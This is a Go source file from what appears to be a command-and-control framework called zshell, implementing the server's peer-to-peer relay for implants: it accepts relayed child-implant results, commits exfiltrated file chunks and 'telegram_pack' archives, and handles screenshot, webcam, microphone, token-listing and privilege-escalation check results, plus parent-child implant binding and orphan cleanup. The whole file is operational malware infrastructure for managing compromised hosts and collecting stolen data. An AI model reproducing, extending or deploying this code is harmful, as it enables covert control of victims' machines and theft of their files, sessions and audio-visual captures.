package server

import (
	"encoding/base64"
	"errors"
	"fmt"
	"log/slog"
	"strings"
	"time"

	"github.com/r0si/zshell/internal/db"
	"github.com/r0si/zshell/pkg/protocol"
	"gorm.io/gorm"
)

// ── P2P relay (parent-forwarded child results + opaque envelopes) ───────────

func (s *Server) processRelayedResults(relayed []relayedData, parentUUID string, now time.Time) error {
	// Batch-load all tasks referenced by any relayed child
	relayTaskIDs := make([]uint, 0, len(relayed)*2)
	relayTaskIDSet := make(map[uint]struct{})
	for _, rd := range relayed {
		for _, r := range rd.Results {
			if r.TaskID > 0 {
				if _, ok := relayTaskIDSet[r.TaskID]; !ok {
					relayTaskIDs = append(relayTaskIDs, r.TaskID)
					relayTaskIDSet[r.TaskID] = struct{}{}
				}
			}
		}
	}
	var relayedTasks []db.Task
	if len(relayTaskIDs) > 0 {
		if err := s.db.Where("id IN ?", relayTaskIDs).Limit(len(relayTaskIDs)).Find(&relayedTasks).Error; err != nil {
			return fmt.Errorf("batch-load relayed tasks: %w", err)
		}
	}
	relayTaskMap := make(map[uint]*db.Task, len(relayedTasks))
	for i := range relayedTasks {
		relayTaskMap[relayedTasks[i].ID] = &relayedTasks[i]
	}

	childIDs := make([]string, 0, len(relayed))
	childAgentMap := make(map[string]*db.Implant, len(relayed))

	for _, rd := range relayed {
		childIDs = append(childIDs, rd.AgentID)
	}
	if len(childIDs) > 0 {
		var childAgents []db.Implant
		if err := s.db.Where("id IN ? AND parent_id = ?", childIDs, parentUUID).Limit(len(childIDs)).Find(&childAgents).Error; err != nil {
			return fmt.Errorf("batch-load relayed child agents: %w", err)
		}
		childAgentMap = make(map[string]*db.Implant, len(childAgents))
		for i := range childAgents {
			childAgentMap[childAgents[i].ID] = &childAgents[i]
		}
	}

	for _, rd := range relayed {
		if _, ok := childAgentMap[rd.AgentID]; !ok {
			return fmt.Errorf("P2P relay from non-child agent %q", rd.AgentID)
		}
		if err := s.processTaskAcknowledgements(rd.AgentID, rd.AckTaskIDs, now); err != nil {
			return fmt.Errorf("acknowledge relayed child %s tasks: %w", rd.AgentID, err)
		}
		for _, r := range rd.Results {
			if s.isResultDuplicate(rd.AgentID, r) {
				continue
			}
			task, ok := relayTaskMap[r.TaskID]
			if !ok || !strings.EqualFold(task.AgentID, rd.AgentID) {
				return fmt.Errorf("relayed task %d does not belong to child %s", r.TaskID, rd.AgentID)
			}
			if task.Status == "cancelled" {
				if task.Type == protocol.TaskTypeTelegramPack {
					s.dropTelegramPackArchive(task.ID)
				}
				s.captureLateResult(task, r, rd.AgentID, now)
				s.markResultCommitted(rd.AgentID, r)
				continue
			}
			if r.ResultID != "" && task.LastResultID == r.ResultID && (task.Status == "completed" || task.Status == "failed") {
				s.markResultCommitted(rd.AgentID, r)
				continue
			}
			if r.EncryptedWithTaskKey {
				if err := decryptTaskResultKey(task.TaskKey, &r); err != nil {
					return fmt.Errorf("decrypt relayed task %d result: %w", r.TaskID, err)
				}
			}
			if task.AcknowledgedAt == nil {
				acknowledgedAt := now
				task.AcknowledgedAt = &acknowledgedAt
			}
			if r.Partial {
				switch task.Status {
				case "pending", "running", "sent":
				default:
					s.markResultCommitted(rd.AgentID, r)
					continue
				}
				committed, err := s.persistPartialTaskResult(task, r, now)
				if err != nil {
					return fmt.Errorf("persist relayed partial task %d result: %w", task.ID, err)
				}
				if !committed {
					s.markResultCommitted(rd.AgentID, r)
					continue
				}
				s.markResultCommitted(rd.AgentID, r)
				s.broadcastTaskUpdate(rd.AgentID, *task)
				continue
			}
			switch task.Status {
			case "pending", "running", "sent":
			default:
				s.markResultCommitted(rd.AgentID, r)
				continue
			}

			childAgent := *childAgentMap[rd.AgentID]
			// telegram_pack auto-exfil chunks relayed from a child: stage them
			// in memory under the task id; the manifest result commits them.
			var relayTelegramStageErr error
			if task.Type == protocol.TaskTypeTelegramPack && r.Type == "upload" && r.Output != "" {
				if serr := s.stageTelegramPackChunk(rd.AgentID, task, r, now); serr != nil {
					s.dropTelegramPackArchive(task.ID)
					relayTelegramStageErr = fmt.Errorf("telegram_pack archive chunk rejected: %w", serr)
					r.Output = ""
					r.Encoding = ""
				} else {
					s.markResultCommitted(rd.AgentID, r)
					continue
				}
			}
			if task.TransferID != nil && (task.Type == "upload" || task.Type == "download") {
				handled, terr := s.commitTransferChunk(childAgent, r, task, now)
				if terr != nil {
					if errors.Is(terr, errTransferStale) {
						s.markResultCommitted(rd.AgentID, r)
						continue
					}
					return fmt.Errorf("commit relayed transfer task %d: %w", task.ID, terr)
				}
				if handled {
					s.markResultCommitted(rd.AgentID, r)
					continue
				}
			}

			finalStatus := "completed"
			if r.Error != "" || relayTelegramStageErr != nil {
				finalStatus = "failed"
				if r.Error != "" {
					task.Error = r.Error
				} else {
					task.Error = relayTelegramStageErr.Error()
				}
			}
			task.Result = decodeTaskResult(r.Type, r.Encoding, r.Output)
			if r.SHA256 != "" {
				task.ResultSHA256 = r.SHA256
			}
			if r.Mtime > 0 {
				task.ResultModTime = r.Mtime
			}
			if r.ResultID != "" {
				task.LastResultID = r.ResultID
			}
			task.UpdatedAt = now

			// A relay parent never holds the child's chain key. Verify the
			// child's link before accepting exfil bytes or parsing the result.
			// (telegram_pack archive chunks were already chain-verified by the
			// staging step above, or rejected there with relayTelegramStageErr.)
			if (r.Type == "upload" || r.Type == "download") && relayTelegramStageErr == nil {
				chunk := []byte(r.Output)
				if r.Encoding == "base64" && r.Output != "" {
					decoded, err := base64.StdEncoding.DecodeString(r.Output)
					if err != nil {
						return fmt.Errorf("decode relayed file chunk for task %d: %w", task.ID, err)
					}
					chunk = decoded
				}
				if err := s.verifyAndCommitChain(rd.AgentID, task.ID, r.MAC, chunk); err != nil {
					return fmt.Errorf("relayed file chunk integrity for task %d: %w", task.ID, err)
				}
			}
			if r.Type != "screenshot" && r.Type != "webcam" && r.Type != "mic" && len(task.Result) > MaxResultSize {
				task.Result = truncateString(task.Result, MaxResultSize)
			}
			if r.Type == "token_list_procs" && task.Result != "" {
				task.Result = FormatTokenProcsFromJSON(task.Result)
			}
			if r.Type == task.Type && task.Type == "privesc_check" && task.Result != "" {
				task.Result = formatPrivescStructuredResult(task.Result)
			}
			if task.Type == protocol.TaskTypeTelegramPack {
				if finalStatus == "completed" {
					if terr := s.finishTelegramPackArchive(rd.AgentID, task, &r); terr != nil {
						task.Result = ""
						task.Error = terr.Error()
						finalStatus = "failed"
					} else {
						task.Result = r.Output
					}
				} else {
					s.dropTelegramPackArchive(task.ID)
				}
			}

			dbTask := *task
			dbTask.Status = finalStatus
			if err := s.encryptTaskFieldsOrBlank(&dbTask); err != nil {
				return fmt.Errorf("encrypt relayed task %d result: %w", task.ID, err)
			}
			committed, err := s.commitTaskResult(task, dbTask, now)
			if err != nil {
				return fmt.Errorf("save relayed task %d result: %w", task.ID, err)
			}
			if !committed {
				s.markResultCommitted(rd.AgentID, r)
				continue
			}
			s.markResultCommitted(rd.AgentID, r)
			s.afterTaskResultCommit(childAgent, task, r, now, true)
			s.broadcastTaskUpdate(rd.AgentID, *task)
			slog.Info("P2P relayed task result processed", "child", rd.AgentID, "task_id", r.TaskID)
		}
		slog.Info("P2P relayed data processed for child", "parent", parentUUID, "child", rd.AgentID)
	}

	// last_seen advances only for verified children (present in childAgentMap
	// with this parent binding). Unverified IDs must not move presence: a
	// forged childID would otherwise paint topology/online status.
	verifiedIDs := make([]string, 0, len(childAgentMap))
	for id := range childAgentMap {
		verifiedIDs = append(verifiedIDs, id)
	}
	if len(verifiedIDs) > 0 {
		if err := s.withBusyRetryDB("enroll", func() *gorm.DB {
			return s.db.Model(&db.Implant{}).Where("id IN ?", verifiedIDs).Update("last_seen", now)
		}).Error; err != nil {
			slog.Error("Failed to batch-update child agent last_seen", "parent", parentUUID, "error", err)
		}
	}
	return nil
}

// maxRelayEnvelopeSize caps a single relayed child envelope (JSON with a
// base64 ciphertext payload; a decrypted request is bounded separately by
// Crypto.MaxDecryptedPayloadSize).
const maxRelayEnvelopeSize = 16 << 20 // 16 MiB

// maxRelayDepth bounds P2P envelope relay nesting depth. Nested frames are
// flattened per beacon round (a child's own RelayedFrames are clipped before
// its request is processed), so legitimate traffic never nests; the bound is
// defense-in-depth against a future path reintroducing recursion.
const maxRelayDepth = 4

// processRelayedEnvelopes handles opaque child envelopes forwarded by a P2P
// parent. Each envelope is authenticated against the child's own session key
// (never derived from the parent), so a compromised parent cannot read,
// forge, or alter a child's traffic — it is a transparent byte relay only.
// Valid frames are processed exactly like a direct beacon (registration,
// handshake and encrypted frames all work), and the child's response
// envelope is returned to the parent for verbatim forwarding.
//
// depth is the explicit nesting level (0 for a direct beacon's frames):
// the old process-global counter misfired under concurrency (N simultaneous
// parent beacons read as depth N and dropped legitimate relays), while true
// nesting is flattened per round and can never legitimately exceed 1.
func (s *Server) processRelayedEnvelopes(frames []relayedFrame, parentUUID, publicIP string, now time.Time, depth int, frameSize, budget int) ([]relayedReply, error) {
	if len(frames) == 0 {
		return nil, nil
	}

	if depth > maxRelayDepth {
		slog.Warn("P2P relay depth exceeded, dropping envelope relay", "parent", parentUUID, "depth", depth)
		s.LogAuditRecord(nil, "relay_depth_exceeded", "agent", parentUUID, "dropping P2P envelope relay batch", true, nil)
		return nil, nil
	}

	replies := make([]relayedReply, 0, len(frames))
	for _, rf := range frames {
		if rf.AgentID == "" || !isValidAgentID(rf.AgentID) {
			slog.Warn("P2P relay dropped: invalid child agent id", "parent", parentUUID)
			continue
		}
		if len(rf.Envelope) == 0 || len(rf.Envelope) > maxRelayEnvelopeSize {
			slog.Warn("P2P relay dropped: bad envelope size", "parent", parentUUID, "child", rf.AgentID, "size", len(rf.Envelope))
			continue
		}

		childEnv, childReq, kind := s.decodeBeaconEnvelope(rf.Envelope)
		if kind == frameRejected {
			// Embed the resync as this child's reply so relayed children
			// recover exactly like direct ones.
			if body, ok := s.resyncResponseFor(childEnv); ok {
				replies = append(replies, relayedReply{AgentID: rf.AgentID, Envelope: body})
			} else {
				slog.Warn("P2P relay dropped: child frame rejected", "parent", parentUUID, "child", rf.AgentID)
			}
			continue
		}

		// Enforce the parent-child relationship. A child may only be relayed
		// by its registered parent (the operator links children in the
		// topology view); an unbound child is bound on first relay so that
		// register/handshake frames can bootstrap through the parent.
		if !s.bindRelayChildToParent(rf.AgentID, parentUUID) {
			slog.Warn("P2P relay dropped: child not linked to this parent", "parent", parentUUID, "child", rf.AgentID)
			continue
		}

		var replyBytes []byte
		var ok bool
		if kind == frameEncrypted {
			// Clip the child's nested relay fields: children relaying in turn
			// is handled by the next beacon round, not recursive inlining.
			childReq.RelayedFrames = nil
			resp := s.processBeaconWithBudget(childReq, publicIP, frameSize, budget)
			if resp.ResultsRejected {
				return replies, fmt.Errorf("relayed child %s result persistence failed", rf.AgentID)
			}
			if s.sessionManager != nil && s.sessionManager.NeedsRekey(rf.AgentID, BeaconSessionRekeyMessages) {
				resp.Rekey = true
			}
			replyBytes, ok = s.buildBeaconResponse(rf.AgentID, childEnv.Seq, resp)
		} else {
			replyBytes, ok = s.processAuthFrame(childEnv, kind)
		}
		if !ok {
			slog.Warn("P2P relay failed to build child response", "parent", parentUUID, "child", rf.AgentID)
			continue
		}
		replies = append(replies, relayedReply{AgentID: rf.AgentID, Envelope: replyBytes})
	}
	return replies, nil
}

// reapOrphanedRelayChildren unbinds children of long-dead parents and
// requeues their unacked tasks claimed by the dead parent. Without this a
// parent outage starves its children: fetchRelayedChildTasks only serves the
// bound parent, while the tasks sit running/claimed forever. A re-beaconing
// parent re-binds children lazily via bindRelayChildToParent, so an
// intervening unbind is self-healing.
func (s *Server) reapOrphanedRelayChildren() {
	var parents []db.Implant
	if err := s.db.Where("id IN (?)", s.db.Model(&db.Implant{}).Select("DISTINCT parent_id").Where("parent_id <> ''")).Find(&parents).Error; err != nil {
		slog.Error("Relay orphan sweep: parent lookup failed", "err", err)
		return
	}
	now := time.Now()
	for _, p := range parents {
		// Dead = past twice its own effective offline threshold.
		deadline := p.LastSeen.Add(2 * s.offlineThresholdFor(p))
		if now.Before(deadline) {
			continue
		}
		// Unbind its children (conditional: a concurrent re-beacon that
		// flipped the parent back online does not stop this row-level
		// update, but bindRelayChildToParent re-binds on next relay).
		var childIDs []string
		if err := s.db.Model(&db.Implant{}).Where("parent_id = ?", p.ID).Pluck("id", &childIDs).Error; err != nil {
			continue
		}
		if len(childIDs) == 0 {
			continue
		}
		if err := s.db.Model(&db.Implant{}).Where("parent_id = ?", p.ID).Update("parent_id", "").Error; err != nil {
			slog.Error("Relay orphan sweep: unbind failed", "parent", p.ID, "err", err)
			continue
		}
		// Requeue unacked tasks the dead parent had claimed so they become
		// claimable again (by a new parent or direct beacon).
		res := s.db.Model(&db.Task{}).
			Where("agent_id IN ? AND status = ? AND claimed_by = ? AND acknowledged_at IS NULL", childIDs, "running", p.ID).
			Updates(map[string]interface{}{
				"status": "pending", "claimed_by": "", "claimed_at": time.Time{},
				"delivery_attempts": gorm.Expr("delivery_attempts + 1"),
			})
		if res.Error != nil {
			slog.Error("Relay orphan sweep: requeue failed", "parent", p.ID, "err", res.Error)
			continue
		}
		slog.Info("Relay orphan sweep: unbound dead parent", "parent", p.ID,
			"children", len(childIDs), "requeued", res.RowsAffected)
		s.LogAuditRecord(nil, "relay_orphan_reap", "agent", p.ID, "unbound dead relay parent", true, nil)
	}
}

// bindRelayChildToParent enforces/lazily binds the parent-child link for a
// relayed child. A child with no DB row (fresh registration through the
// parent) is bound to the relaying parent; a child already linked to a
// different parent is rejected (protects against relay hijacking).
func (s *Server) bindRelayChildToParent(childID, parentUUID string) bool {
	var agent db.Implant
	// Unscoped so a soft-deleted child row is still found and restored rather
	// than causing a primary-key conflict on Create.
	err := s.db.Unscoped().Where("id = ?", childID).First(&agent).Error
	if err == gorm.ErrRecordNotFound {
		// A fresh child belongs to the relaying parent's tenant: the mesh
		// grows inside the team that owns the parent, not the bootstrap
		// default (a legacy tenant-0 parent keeps its legacy 0 and is
		// self-healed by the regular beacon path).
		var parentTenant uint
		var parent db.Implant
		if perr := s.db.Select("tenant_id").Where("id = ?", parentUUID).First(&parent).Error; perr == nil {
			parentTenant = parent.TenantID
		} else {
			parentTenant = s.defaultTenantID()
		}
		row := db.Implant{ID: childID, ParentID: parentUUID, TenantID: parentTenant, LastSeen: time.Now(), Status: "online"}
		if cerr := s.withBusyRetryDB("enroll", func() *gorm.DB {
			return s.db.Create(&row)
		}).Error; cerr != nil {
			// Concurrent create raced: re-check the winner's parent binding.
			if rerr := s.db.Unscoped().Where("id = ?", childID).First(&agent).Error; rerr != nil {
				slog.Debug("bindRelayChildToParent create raced", "child", childID, "error", cerr)
				return false
			}
			if agent.ParentID != "" && agent.ParentID != parentUUID {
				return false
			}
			if agent.ParentID == "" {
				res := s.db.Unscoped().Model(&db.Implant{}).Where("id = ? AND (parent_id = '' OR parent_id IS NULL)", childID).Update("parent_id", parentUUID)
				return res.Error == nil && res.RowsAffected == 1
			}
			return true
		}
		return true
	}
	if err != nil {
		slog.Error("Failed to check relay child link", "child", childID, "error", err)
		return false
	}
	if agent.DeletedAt.Valid {
		s.db.Unscoped().Model(&db.Implant{}).Where("id = ?", childID).Update("deleted_at", nil)
	}
	if agent.ParentID == "" {
		res := s.db.Unscoped().Model(&db.Implant{}).Where("id = ? AND (parent_id = '' OR parent_id IS NULL)", childID).Update("parent_id", parentUUID)
		return res.Error == nil && res.RowsAffected == 1
	}
	return agent.ParentID == parentUUID
}
